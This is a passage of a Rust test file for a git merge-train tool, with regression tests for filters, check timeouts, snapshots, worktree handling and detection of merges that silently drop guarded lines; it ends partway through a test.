//! One test per problem an adversarial review found (and probes confirmed)
//! after the first version: each failed before its fix.

mod common;

use std::process::Command;
use std::time::{Duration, Instant};

use common::{TestRepo, seeded};
use gitgo_merge::holds::Holds;
use gitgo_merge::resolve::{self, FinishOptions, Prepared};
use gitgo_merge::snapshot::{self, Snapshot, SnapshotOptions};
use gitgo_merge::train::{
    Outcome, TargetMove, TrainOptions, TrainReport, default_check_dir, run, run_check,
};
use gitgo_merge::tree::{ConflictKind, merge_tree};
use gitgo_merge::{Error, Policy};

fn policy() -> Policy {
    Policy::default()
}

fn opts() -> TrainOptions {
    TrainOptions::default()
}

fn outcome<'a>(r: &'a TrainReport, branch: &str) -> &'a Outcome {
    &r.branches
        .iter()
        .find(|b| b.branch == branch)
        .unwrap_or_else(|| panic!("{branch} not in report: {:#?}", r.branches))
        .outcome
}

fn saved(s: Snapshot) -> (String, gitgo_merge::Oid) {
    match s {
        Snapshot::Saved {
            refname, commit, ..
        } => (refname, commit),
        other @ Snapshot::Unchanged { .. } => panic!("expected a snapshot, got {other:?}"),
    }
}

/// Runs this test binary again, only `name`, with `env`; the child prints
/// `child-ok` when its half passed.
fn in_child(name: &str, env: &[(&str, &std::path::Path)]) {
    let mut cmd = Command::new(std::env::current_exe().unwrap());
    cmd.args(["--exact", name, "--nocapture", "--test-threads=1"])
        .env("GITGO_MERGE_CHILD", "1")
        .env_remove("XDG_CONFIG_HOME");
    for (k, v) in env {
        cmd.env(k, v);
    }
    let out = cmd.output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success() && stdout.contains("child-ok"),
        "{stdout}{}",
        String::from_utf8_lossy(&out.stderr)
    );
}

// 1. The fast-forward of a checked-out target writes what `git checkout`
//    would: the user's own smudge filters (LFS is one) run.
#[test]
fn fast_forward_of_a_checked_out_target_runs_the_users_filters() {
    if std::env::var_os("GITGO_MERGE_CHILD").is_none() {
        let probe = TestRepo::new();
        let home = probe.path().with_extension("home");
        std::fs::create_dir_all(&home).unwrap();
        std::fs::write(
            home.join(".gitconfig"),
            "[filter \"up\"]\n\tsmudge = tr a-z A-Z\n\tclean = tr A-Z a-z\n",
        )
        .unwrap();
        in_child(
            "fast_forward_of_a_checked_out_target_runs_the_users_filters",
            &[("HOME", &home)],
        );
        return;
    }
    let mut t = seeded();
    t.write(".gitattributes", "*.up filter=up\n");
    t.commit("filter");
    t.branch("feat/a");
    t.write("x.up", "hello world\n");
    t.commit("a");
    t.checkout("main");
    t.write("m.txt", "m\n");
    t.commit("m");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(matches!(r.target_move, TargetMove::Moved { .. }), "{r:#?}");
    assert_eq!(
        t.read("x.up"),
        "HELLO WORLD\n",
        "smudged as a checkout would"
    );
    println!("child-ok");
}

// 2. A check that writes a lot to stderr does not stall on a full pipe.
#[test]
fn a_check_with_lots_of_stderr_does_not_stall() {
    let t = seeded();
    let repo = t.repo();
    let tip = repo.commit("HEAD").unwrap();
    let started = Instant::now();
    let (ok, out) = run_check(
        &repo,
        &tip,
        "head -c 300000 /dev/zero | tr '\\0' x >&2; echo done",
        Duration::from_secs(60),
        &t.path().with_extension("check"),
    )
    .unwrap();
    assert!(ok, "{}", &out[out.len().saturating_sub(200)..]);
    assert!(out.contains("done"));
    assert!(
        started.elapsed() < Duration::from_secs(30),
        "{:?}",
        started.elapsed()
    );
}

// 3. The timeout bounds the check, even when it started children; and what a
//    passing check leaves running does not hold the train up either.
#[test]
fn the_check_timeout_kills_everything_the_check_started() {
    let t = seeded();
    let repo = t.repo();
    let tip = repo.commit("HEAD").unwrap();
    let dir = t.path().with_extension("check");
    // Under 25s proves it: the check sleeps 30s. The rest is checkout setup,
    // which can take seconds on a loaded machine.
    let started = Instant::now();
    let (ok, out) = run_check(&repo, &tip, "sleep 30; true", Duration::from_secs(1), &dir).unwrap();
    assert!(!ok && out.contains("timed out"), "{out}");
    assert!(
        started.elapsed() < Duration::from_secs(25),
        "{:?}",
        started.elapsed()
    );

    let started = Instant::now();
    let (ok, _) = run_check(
        &repo,
        &tip,
        "(sleep 30 &); echo started",
        Duration::from_secs(60),
        &dir,
    )
    .unwrap();
    assert!(ok);
    assert!(
        started.elapsed() < Duration::from_secs(25),
        "{:?}",
        started.elapsed()
    );
}

// 4. A merge that puts back the branch's old version of a line the target
//    changed reverts the target's edit: a drop, not an edit.
#[test]
fn reverting_the_targets_edit_inside_a_merge_is_a_drop() {
    let mut t = seeded();
    t.write("cfg.rs", "let retries = compute_retries(config, 5);\n");
    t.commit("cfg");
    t.branch("feat/x");
    t.write("x.txt", "own work\n");
    t.commit("own work");
    t.checkout("main");
    t.write("cfg.rs", "let retries = compute_retries(config, 10);\n");
    t.commit("main raises retries");
    t.checkout("feat/x");
    let _ = t.git_raw(&["merge", "-q", "--no-commit", "main"]);
    t.write("cfg.rs", "let retries = compute_retries(config, 5);\n");
    t.commit("merge main (keeps the old value)");
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/x") {
        Outcome::Held { reason } => assert!(reason.starts_with("drops "), "{reason}"),
        other => panic!("{other:?}"),
    }
    assert_eq!(
        t.read("cfg.rs"),
        "let retries = compute_retries(config, 10);\n"
    );
}

// 5. Starting a job again never deletes what someone typed into the old one.
#[test]
fn a_new_job_never_deletes_an_old_jobs_edits() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write(
        "base.txt",
        "one\nBRANCH version of the second line\nthree\n",
    );
    t.commit("branch");
    t.checkout("main");
    t.write("base.txt", "one\nMAIN version of the second line\nthree\n");
    t.commit("main");
    let repo = t.repo();
    let job = match resolve::prepare(&repo, &policy(), "feat/c", "agent-a", false).unwrap() {
        Prepared::Job { job } => job,
        other => panic!("{other:?}"),
    };
    let work = job.work_dir().join("base.txt");
    std::fs::write(&work, "agent A's careful resolution\n").unwrap();
    // Another agent, and the same one again, are both refused.
    for owner in ["agent-b", "agent-a"] {
        let e = resolve::prepare(&repo, &policy(), "feat/c", owner, false).unwrap_err();
        assert!(matches!(e, Error::Conflict(_)), "{owner}: {e:?}");
        assert_eq!(
            std::fs::read_to_string(&work).unwrap(),
            "agent A's careful resolution\n"
        );
    }
    // Forced: a fresh job, and the edits moved aside.
    assert!(matches!(
        resolve::prepare(&repo, &policy(), "feat/c", "agent-b", true).unwrap(),
        Prepared::Job { .. }
    ));
    let aside = repo.common_dir().join("gitgo-merge/jobs-replaced");
    let kept = std::fs::read_dir(&aside).unwrap().flatten().any(|e| {
        std::fs::read_to_string(e.path().join("work/base.txt")).is_ok_and(|s| s.contains("careful"))
    });
    assert!(kept, "old edits kept under {}", aside.display());
    // An untouched job of one's own is simply replaced.
    assert!(matches!(
        resolve::prepare(&repo, &policy(), "feat/c", "agent-b", false).unwrap(),
        Prepared::Job { .. }
    ));
}

// 6. Edits to assume-unchanged and skip-worktree files are saved.
#[test]
fn snapshots_save_edits_git_was_told_not_to_look_at() {
    let mut t = seeded();
    t.git(&["update-index", "--assume-unchanged", "base.txt"]);
    t.git(&["update-index", "--skip-worktree", "shared.txt"]);
    t.write("base.txt", "assumed unchanged, but edited\n");
    t.write("shared.txt", "skipped, but edited\n");
    let (_, commit) = saved(snapshot::take(&t.repo(), &SnapshotOptions::default()).unwrap());
    assert_eq!(
        t.show(commit.as_str(), "base.txt"),
        "assumed unchanged, but edited"
    );
    assert_eq!(t.show(commit.as_str(), "shared.txt"), "skipped, but edited");
    // The user's index keeps its bits.
    let v = t.git(&["ls-files", "-v", "base.txt", "shared.txt"]);
    assert!(
        v.contains("h base.txt") && v.contains("S shared.txt"),
        "{v}"
    );
}

// 7. What the user's own excludes file hides stays out of snapshots.
#[test]
fn snapshots_honour_the_users_excludes_file() {
    let mut t = seeded();
    let ignore = t.path().with_extension("home");
    std::fs::create_dir_all(&ignore).unwrap();
    let file = ignore.join("ignore");
    std::fs::write(&file, "local-secrets.yml\n").unwrap();
    t.git(&["config", "core.excludesFile", &file.to_string_lossy()]);
    t.write("local-secrets.yml", "password: hunter2hunter2\n");
    t.write("work.txt", "real work\n");
    assert!(!t.git(&["status", "--porcelain"]).contains("local-secrets"));
    let (_, commit) = saved(snapshot::take(&t.repo(), &SnapshotOptions::default()).unwrap());
    let tree = t.git(&["ls-tree", "-r", "--name-only", commit.as_str()]);
    assert!(
        tree.contains("work.txt") && !tree.contains("local-secrets"),
        "{tree}"
    );
}

// 8. A snapshot ref left by a deleted branch does not block a new name.
#[test]
fn a_clashing_snapshot_ref_falls_back_to_a_flat_name() {
    let mut t = seeded();
    t.git(&["update-ref", "refs/gitgo/snapshots/heads/fix", "HEAD"]);
    t.branch("fix/x");
    t.write("base.txt", "edited on fix/x\n");
    let (refname, _) = saved(snapshot::take(&t.repo(), &SnapshotOptions::default()).unwrap());
    assert!(
        refname.starts_with("refs/gitgo/snapshots/renamed/"),
        "{refname}"
    );
    // The next one finds it again.
    assert!(matches!(
        snapshot::take(&t.repo(), &SnapshotOptions::default()).unwrap(),
        Snapshot::Unchanged { .. }
    ));
}

// 9. Sparse checkouts: new files outside the cone are saved, and files
//    simply not checked out are not recorded as deleted.
#[test]
fn snapshots_work_in_a_sparse_checkout() {
    let mut t = seeded();
    t.write("a/in.txt", "in the cone\n");
    t.write("b/out.txt", "outside the cone\n");
    t.commit("dirs");
    t.git(&["sparse-checkout", "set", "--cone", "a"]);
    assert!(!t.path().join("b/out.txt").exists());
    t.write("b/new.txt", "new outside the cone\n");
    t.write("a/in.txt", "edited in the cone\n");
    let (_, commit) = saved(snapshot::take(&t.repo(), &SnapshotOptions::default()).unwrap());
    let tree = t.git(&["ls-tree", "-r", "--name-only", commit.as_str()]);
    assert!(tree.contains("b/new.txt"), "{tree}");
    assert!(
        tree.contains("b/out.txt"),
        "not checked out is not deleted: {tree}"
    );
    assert_eq!(t.show(commit.as_str(), "a/in.txt"), "edited in the cone");
}

// 10. File names with spaces or quotes: the branch's own deletions are
//     still recognised.
#[test]
fn deliberate_deletions_in_oddly_named_files_are_not_drops() {
    for name in ["my file.rs", "odd\"name.rs"] {
        let mut t = seeded();
        t.write(name, "fn keep() { println!(\"kept line here\"); }\nfn gone() { println!(\"removed on purpose\"); }\n");
        t.commit("add");
        t.branch("feat/cleanup");
        t.write(name, "fn keep() { println!(\"kept line here\"); }\n");
        t.commit("remove gone() on purpose");
        t.checkout("main");
        t.write("m.txt", "m\n");
        t.commit("m");
        t.checkout("feat/cleanup");
        t.git(&["merge", "-q", "--no-edit", "main"]);
        t.checkout("main");
        let r = run(&t.repo(), &policy(), &opts()).unwrap();
        assert!(
            matches!(outcome(&r, "feat/cleanup"), Outcome::Merged { .. }),
            "{name}: {:#?}",
            r.branches
        );
    }
}

// 11a. A target in the middle of a rebase is not moved under it.
#[test]
fn a_target_being_rebased_is_parked_not_moved() {
    let mut t = seeded();
    t.branch("other");
    t.write("base.txt", "one\nOTHER\nthree\n");
    t.commit("other");
    t.checkout("main");
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    t.write("base.txt", "one\nMAIN\nthree\n");
    t.commit("main");
    let before = t.tip("main");
    assert!(
        !t.git_raw(&["rebase", "other"]).status.success(),
        "precondition: stopped rebase"
    );
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match &r.target_move {
        TargetMove::Parked { why, .. } => assert!(why.contains("rebased"), "{why}"),
        other => panic!("{other:?}"),
    }
    assert_eq!(t.tip("main"), before);
    t.git(&["rebase", "--abort"]);
    assert_eq!(t.tip("main"), before);
}

// 11b. A registered worktree whose directory is gone breaks nothing.
#[test]
fn a_prunable_worktree_does_not_break_the_train() {
    let mut t = seeded();
    t.git(&["branch", "trunk"]);
    let wt = t.path().with_extension("wt");
    t.git(&["worktree", "add", "-q", &wt.to_string_lossy(), "trunk"]);
    std::fs::remove_dir_all(&wt).unwrap();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    let p = Policy {
        target: "trunk".into(),
        ..Policy::default()
    };
    let r = run(&t.repo(), &p, &opts()).unwrap();
    assert!(matches!(r.target_move, TargetMove::Moved { .. }), "{r:#?}");
}

// 12. A drop check that ran out of time does not wave the merge through.
#[test]
fn a_drop_check_out_of_time_defers_the_branch() {
    let mut t = seeded();
    t.branch("feat/x");
    t.write(
        "shared.txt",
        "fn alpha() { println!(\"alpha, edited on the branch\"); }\n",
    );
    t.commit("edit");
    t.checkout("main");
    t.write("m.txt", "m\n");
    t.commit("m");
    t.checkout("feat/x");
    t.git(&["merge", "-q", "--no-edit", "main"]);
    t.checkout("main");
    let o = TrainOptions {
        drop_budget: Duration::ZERO,
        ..opts()
    };
    let r = run(&t.repo(), &policy(), &o).unwrap();
    assert!(
        matches!(outcome(&r, "feat/x"), Outcome::Deferred { .. }),
        "{:#?}",
        r.branches
    );
}

// AL R2-4. With drops reported rather than blocking (`--report-drops`), a
//          drop check that ran out of time merged the branch with no
//          report and no word: read as "nothing dropped".
#[test]
fn a_drop_check_out_of_time_is_said_when_drops_only_report() {
    let mut t = seeded();
    t.branch("feat/x");
    t.write(
        "shared.txt",
        "fn alpha() { println!(\"alpha, edited on the branch\"); }\n",
    );
    t.commit("edit");
    t.checkout("main");
    t.write("m.txt", "m\n");
    t.commit("m");
    t.checkout("feat/x");
    t.git(&["merge", "-q", "--no-edit", "main"]);
    t.checkout("main");
    let o = TrainOptions {
        drop_budget: Duration::ZERO,
        block_drops: false,
        ..opts()
    };
    let r = run(&t.repo(), &policy(), &o).unwrap();
    let b = r.branches.iter().find(|b| b.branch == "feat/x").unwrap();
    assert!(
        matches!(b.outcome, Outcome::Merged { .. }),
        "{:#?}",
        r.branches
    );
    assert!(
        b.problems.iter().any(|p| p.code == "drop_unchecked"),
        "{:#?}",
        b.problems
    );
    assert!(
        b.dropped.as_ref().is_some_and(|d| d.partial),
        "{:#?}",
        b.dropped
    );
}

// AL R2-4 (unchecked half). With `--report-drops`, an unchecked binary file
// drop still keeps the DropReport and emits a `drop_unchecked` warning.
#[test]
fn an_unchecked_drop_check_is_said_when_drops_only_report() {
    let mut t = seeded();
    t.write_bytes("logo.bin", b"\x00\x01base logo\n");
    t.commit("logo");
    t.branch("feat/x");
    t.write("notes.md", "notes\n");
    t.commit("notes");
    t.checkout("main");
    t.write_bytes("logo.bin", b"\x00\x01main logo\n");
    t.commit("main logo");
    t.checkout("feat/x");
    t.git(&["reset", "-q", "--soft", "main"]);
    t.git(&["commit", "-q", "-m", "squashed"]);
    t.checkout("main");
    let o = TrainOptions {
        block_drops: false,
        ..opts()
    };
    let r = run(&t.repo(), &policy(), &o).unwrap();
    let b = r.branches.iter().find(|b| b.branch == "feat/x").unwrap();
    assert!(
        matches!(b.outcome, Outcome::Merged { .. }),
        "{:#?}",
        r.branches
    );
    assert!(
        b.problems
            .iter()
            .any(|p| p.code == "drop_unchecked" && p.detail.contains("logo.bin")),
        "{:#?}",
        b.problems
    );
    assert!(
        b.dropped.as_ref().is_some_and(|d| !d.unchecked.is_empty()),
        "{:#?}",
        b.dropped
    );
}

// 13. Checks run outside the repository.
#[test]
fn the_default_check_dir_is_outside_the_repository() {
    let t = seeded();
    let repo = t.repo();
    let dir = default_check_dir(&repo);
    let top = t.path().canonicalize().unwrap();
    assert!(
        !dir.starts_with(&top) && !dir.starts_with(t.path()),
        "{}",
        dir.display()
    );
}

// 14. A file the project marks `-merge` or `merge=binary` is never merged
//     line by line, though `merge=union` still cannot hide a conflict.
#[test]
fn files_marked_unmergeable_conflict_when_both_sides_change_them() {
    for attr in ["-merge", "merge=binary"] {
        let mut t = seeded();
        t.write(".gitattributes", &format!("*.lock {attr}\n"));
        t.write("deps.lock", "a 1\nb 1\nc 1\nd 1\ne 1\n");
        t.commit("lock");
        t.branch("br");
        t.write("deps.lock", "a 2\nb 1\nc 1\nd 1\ne 1\n");
        t.commit("br");
        t.checkout("main");
        t.write("deps.lock", "a 1\nb 1\nc 1\nd 1\ne 2\n");
        t.commit("main");
        let repo = t.repo();
        let m = merge_tree(&repo, &t.tip("main"), &t.tip("br"))
            .unwrap()
            .unwrap();
        assert!(!m.clean, "{attr}");
        assert_eq!(m.conflicts.len(), 1);
        assert_eq!(m.conflicts[0].kinds, vec![ConflictKind::Unmergeable]);
        assert!(!m.conflicts[0].editable());
    }
}

// 15a. A target that fails its own check still records the holds the run
//      found.
#[test]
fn holds_found_in_a_run_survive_a_failing_target() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write("base.txt", "one\nBRANCH\nthree\n");
    t.commit("c");
    t.checkout("main");
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    t.write("base.txt", "one\nMAIN\nthree\n");
    t.write("BROKEN", "x\n");
    t.commit("main breaks");
    let o = TrainOptions {
        check: Some("test ! -e BROKEN".into()),
        check_dir: Some(t.path().with_extension("check")),
        ..opts()
    };
    let r = run(&t.repo(), &policy(), &o).unwrap();
    assert!(matches!(r.target_move, TargetMove::TargetFailsCheck { .. }));
    let holds = Holds::load(&t.repo()).unwrap();
    assert!(holds.branches.contains_key("feat/c"), "{holds:?}");
}

// 15b. A drop accepted in one resolution stays accepted when a second
//      resolution builds on it.
#[test]
fn an_accepted_drop_stays_accepted_across_resolutions() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write(
        "base.txt",
        "one\nBRANCH version of the second line\nthree\n",
    );
    t.commit("branch");
    t.checkout("main");
    t.write(
        "base.txt",
        "one\nMAIN version of the second line\nthree\nfour: a line main added that we drop\n",
    );
    t.commit("main");
    let repo = t.repo();
    let job = match resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap() {
        Prepared::Job { job } => job,
        other => panic!("{other:?}"),
    };
    std::fs::write(
        job.work_dir().join("base.txt"),
        "one\nBRANCH version of the second line\nthree\n",
    )
    .unwrap();
    let first = resolve::finish(
        &repo,
        &policy(),
        "feat/c",
        &FinishOptions {
            accept_drops: true,
            ..FinishOptions::default()
        },
    )
    .unwrap();
    // main moves on and conflicts with the resolution again.
    t.write(
        "base.txt",
        "one\nMAIN again, third version of line two\nthree\nfour: a line main added that we drop\n",
    );
    t.commit("main again");
    let job = match resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap() {
        Prepared::Job { job } => job,
        other => panic!("{other:?}"),
    };
    assert_eq!(job.ours, first.commit, "builds on the first resolution");
    std::fs::write(
        job.work_dir().join("base.txt"),
        "one\nBRANCH version of the second line; MAIN again, third version of line two\nthree\n",
    )
    .unwrap();
    let second = resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap();
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, &second.branch), Outcome::Merged { .. }),
        "{:#?}",
        r.branches
    );
}

// Found end to end: once a resolution lands, the original branch's conflict
// hold is spent in the same run.
#[test]
fn a_landed_resolution_clears_the_original_branchs_hold() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write(
        "base.txt",
        "one\nBRANCH version of the second line\nthree\n",
    );
    t.commit("branch");
    t.checkout("main");
    t.write("base.txt", "one\nMAIN version of the second line\nthree\n");
    t.commit("main");
    let repo = t.repo();
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(matches!(outcome(&r, "feat/c"), Outcome::Held { .. }));
    let job = match resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap() {
        Prepared::Job { job } => job,
        other => panic!("{other:?}"),
    };
    std::fs::write(
        job.work_dir().join("base.txt"),
        "one\nBRANCH version of the second line, MAIN version of the second line\nthree\n",
    )
    .unwrap();
    resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap();
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(matches!(r.target_move, TargetMove::Moved { .. }), "{r:#?}");
    let holds = Holds::load(&repo).unwrap();
    assert!(!holds.branches.contains_key("feat/c"), "{holds:?}");
}

// Found end to end: the train's check worktree is not someone's work.
#[test]
fn snapshots_of_every_worktree_skip_the_trains_check_worktree() {
    let mut t = seeded();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    let o = TrainOptions {
        check: Some("true".into()),
        check_dir: Some(t.path().with_extension("check")),
        ..opts()
    };
    run(&t.repo(), &policy(), &o).unwrap();
    // The check runs in a clone of its own, not a worktree of the
    // repository.
    assert!(
        !t.git(&["worktree", "list", "--porcelain"])
            .contains(".check"),
        "{}",
        t.git(&["worktree", "list", "--porcelain"])
    );
    t.write("wip.txt", "work in progress\n");
    let all = snapshot::take_all(&t.repo(), &SnapshotOptions::default()).unwrap();
    assert_eq!(all.len(), 1, "{all:?}");
}

// Round two: a second adversarial review of the fixed version.

// R2-1. The check directory is reused or replaced only when it is the
//       train's own check worktree: never someone's checkout or files.
#[test]
fn a_check_dir_holding_someone_elses_work_is_refused() {
    let mut t = seeded();
    let repo = t.repo();
    let tip = repo.commit("HEAD").unwrap();
    let dir = t.path().with_extension("check");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("precious.txt"), "keep me\n").unwrap();
    let r = run_check(&repo, &tip, "true", Duration::from_secs(60), &dir);
    assert!(matches!(r, Err(Error::Invalid(_))), "{r:?}");
    assert_eq!(
        std::fs::read_to_string(dir.join("precious.txt")).unwrap(),
        "keep me\n"
    );
    std::fs::remove_dir_all(&dir).unwrap();

    t.git(&["branch", "trunk"]);
    t.git(&["worktree", "add", "-q", &dir.to_string_lossy(), "trunk"]);
    std::fs::write(dir.join("wip.txt"), "uncommitted\n").unwrap();
    let r = run_check(&repo, &tip, "true", Duration::from_secs(60), &dir);
    assert!(matches!(r, Err(Error::Invalid(_))), "{r:?}");
    assert_eq!(
        std::fs::read_to_string(dir.join("wip.txt")).unwrap(),
        "uncommitted\n"
    );
}

// R2-2. The check runs in its own checkout, not in whatever repository the
//       caller's `GIT_DIR` or `GIT_INDEX_FILE` point at.
#[test]
fn the_check_sees_none_of_the_callers_git_environment() {
    if std::env::var_os("GITGO_MERGE_CHILD").is_none() {
        let probe = TestRepo::new();
        let elsewhere = probe.path().join(".git");
        in_child(
            "the_check_sees_none_of_the_callers_git_environment",
            &[
                ("GIT_DIR", &elsewhere),
                ("GIT_INDEX_FILE", &elsewhere.join("index")),
                ("GIT_WORK_TREE", probe.path()),
            ],
        );
        return;
    }
    let t = seeded();
    let repo = t.repo();
    let tip = repo.commit("HEAD").unwrap();
    let (ok, out) = run_check(
        &repo,
        &tip,
        &format!(
            "test -z \"${{GIT_DIR-}}${{GIT_INDEX_FILE-}}${{GIT_WORK_TREE-}}\" && test \"$(git rev-parse HEAD)\" = {tip} && test -e base.txt"
        ),
        Duration::from_secs(60),
        &t.path().with_extension("check"),
    )
    .unwrap();
    assert!(ok, "{out}");
    println!("child-ok");
}

// R2-3a. A target checked out in two worktrees is not moved under either.
#[test]
fn a_target_checked_out_twice_is_parked() {
    let mut t = seeded();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    let wt = t.path().with_extension("wt");
    t.git(&["worktree", "add", "-q", "-f", &wt.to_string_lossy(), "main"]);
    let before = t.tip("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match &r.target_move {
        TargetMove::Parked { why, .. } => assert!(why.contains("2 worktrees"), "{why}"),
        other => panic!("{other:?}"),
    }
    assert_eq!(t.tip("main"), before);
}

// R2-3b. A locked worktree whose directory is missing (an unmounted volume)
//        still holds its branch: moving the ref would leave it behind.
#[test]
fn a_target_held_by_a_locked_missing_worktree_is_parked() {
    let mut t = seeded();
    t.git(&["branch", "trunk"]);
    let wt = t.path().with_extension("wt");
    t.git(&["worktree", "add", "-q", &wt.to_string_lossy(), "trunk"]);
    t.git(&["worktree", "lock", &wt.to_string_lossy()]);
    std::fs::remove_dir_all(&wt).unwrap();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    let before = t.tip("trunk");
    let p = Policy {
        target: "trunk".into(),
        ..Policy::default()
    };
    let r = run(&t.repo(), &p, &opts()).unwrap();
    match &r.target_move {
        TargetMove::Parked { why, .. } => assert!(why.contains("not there now"), "{why}"),
        other => panic!("{other:?}"),
    }
    assert_eq!(t.tip("trunk"), before);
}

// R2-4. A hold placed while the check runs wins: the branch is not merged.
#[test]
fn a_hold_placed_during_the_check_defers_the_branch() {
    let mut t = seeded();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    let before = t.tip("main");
    let marker = t.path().with_extension("marker");
    let go = t.path().with_extension("go");
    let o = TrainOptions {
        check: Some(format!(
            "touch '{}'; while [ ! -e '{}' ]; do sleep 0.05; done",
            marker.display(),
            go.display()
        )),
        check_dir: Some(t.path().with_extension("check")),
        ..opts()
    };
    let path = t.path().to_owned();
    let train = std::thread::spawn(move || {
        let repo = gitgo_merge::Repo::open(&path).unwrap();
        run(&repo, &policy(), &o).unwrap()
    });
    let started = Instant::now();
    while !marker.exists() {
        assert!(
            started.elapsed() < Duration::from_secs(60),
            "check never ran"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    Holds::hold(&t.repo(), "feat/a", "do not merge yet").unwrap();
    std::fs::write(&go, "").unwrap();
    let r = train.join().unwrap();
    let _ = std::fs::remove_file(&marker);
    let _ = std::fs::remove_file(&go);
    match outcome(&r, "feat/a") {
        Outcome::Deferred { reason } => assert!(reason.contains("held while"), "{reason}"),
        other => panic!("{other:?}"),
    }
    assert_eq!(t.tip("main"), before);
}

// R2-5. The fast-forward in the user's checkout writes the real commit,
//       not a `git replace` stand-in for it.
#[test]
fn replace_refs_do_not_change_what_the_fast_forward_writes() {
    let mut t = seeded();
    t.branch("feat/a");
    t.write("a.txt", "real\n");
    let real = t.commit("a");
    t.checkout("main");
    let fake_tree = {
        t.write("a.txt", "fake\n");
        t.git(&["add", "a.txt"]);
        let tree = t.git(&["write-tree"]);
        t.git(&["reset", "-q", "--hard"]);
        tree
    };
    let fake = t.git(&["commit-tree", &fake_tree, "-p", "main", "-m", "fake"]);
    t.git(&["replace", real.as_str(), &fake]);
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(matches!(r.target_move, TargetMove::Moved { .. }), "{r:#?}");
    assert_eq!(t.read("a.txt"), "real\n");
}

// R2-6. A dropped line that also occurs elsewhere is still dropped: lines
//       are counted, not just found.
#[test]
fn a_dropped_line_with_a_copy_elsewhere_is_still_a_drop() {
    let mut t = seeded();
    t.write(
        "api.rs",
        "fn list(req: Req) {\n    require_auth(&req)?;\n    do_list();\n}\nfn delete(req: Req) {\n    do_delete();\n}\n",
    );
    t.commit("api");
    t.branch("feat/x");
    t.write("x.txt", "own work\n");
    t.commit("own work");
    t.checkout("main");
    t.write(
        "api.rs",
        "fn list(req: Req) {\n    require_auth(&req)?;\n    do_list();\n}\nfn delete(req: Req) {\n    require_auth(&req)?;\n    do_delete();\n}\n",
    );
    t.commit("main guards delete");
    t.checkout("feat/x");
    let _ = t.git_raw(&["merge", "-q", "--no-commit", "main"]);
    t.write(
        "api.rs",
        "fn list(req: Req) {\n    require_auth(&req)?;\n    do_list();\n}\nfn delete(req: Req) {\n    do_delete();\n}\n",
    );
    t.commit("merge main (loses the guard)");
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/x") {
        Outcome::Held { reason } => assert!(reason.starts_with("drops "), "{reason}"),
        other => panic!("{other:?}"),
    }
}

// R2-7. A look-alike line an ordinary commit wrote later does not excuse a
//       line a merge dropped.
#[test]
fn a_look_alike_from_a_later_commit_does_not_excuse_a_drop() {
    let mut t = seeded();
    t.write(
        "hook.rs",
        "fn handle(payload: &[u8]) {\n    process(payload);\n}\n",
    );
    t.commit("hook");
    t.branch("feat/x");
    t.write("x.txt", "own work\n");
    t.commit("own work");
    t.checkout("main");
    t.write(
        "hook.rs",
        "fn handle(payload: &[u8]) {\n    check_signature(&payload, &webhook_secret)?;\n    process(payload);\n}\n",
    );
    t.commit("main verifies signatures");
    t.checkout("feat/x");
    let _ = t.git_raw(&["merge", "-q", "--no-commit", "main"]);
    t.write(
        "hook.rs",
        "fn handle(payload: &[u8]) {\n    process(payload);\n}\n",
    );
    t.commit("merge main (loses the check)");
    t.write(
        "hook.rs",
        "fn handle(payload: &[u8]) {\n    process(payload);\n}\nfn replay(payload: &[u8]) {\n    check_signature(&payload, &webhook_secrets)?;\n}\n",
    );
    t.commit("replay handler");
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/x") {
        Outcome::Held { reason } => assert!(reason.starts_with("drops "), "{reason}"),
        other => panic!("{other:?}"),
    }
}

// R2-8. Picking `delete` for a file the target edited throws the target's
//       edits away: refused like picking ours, unless the drop is accepted.
#[test]
fn deleting_a_file_the_target_edited_needs_the_drop_accepted() {
    let mut t = seeded();
    t.write("old.rs", "fn old() {\n    legacy_path();\n}\n");
    t.commit("old");
    t.branch("feat/c");
    t.rm("old.rs");
    t.commit("branch deletes old.rs");
    t.checkout("main");
    t.write(
        "old.rs",
        "fn old() {\n    legacy_path();\n    audit_log(\"old path still used\");\n}\n",
    );
    t.commit("main edits old.rs");
    let repo = t.repo();
    match resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap() {
        Prepared::Job { .. } => {}
        other => panic!("{other:?}"),
    }
    let picks: std::collections::BTreeMap<String, resolve::Pick> =
        [("old.rs".to_owned(), resolve::Pick::Delete)].into();
    let refused = resolve::finish(
        &repo,
        &policy(),
        "feat/c",
        &FinishOptions {
            picks: picks.clone(),
            ..FinishOptions::default()
        },
    );
    match refused {
        Err(e) => assert!(e.to_string().contains("--accept-drops"), "{e}"),
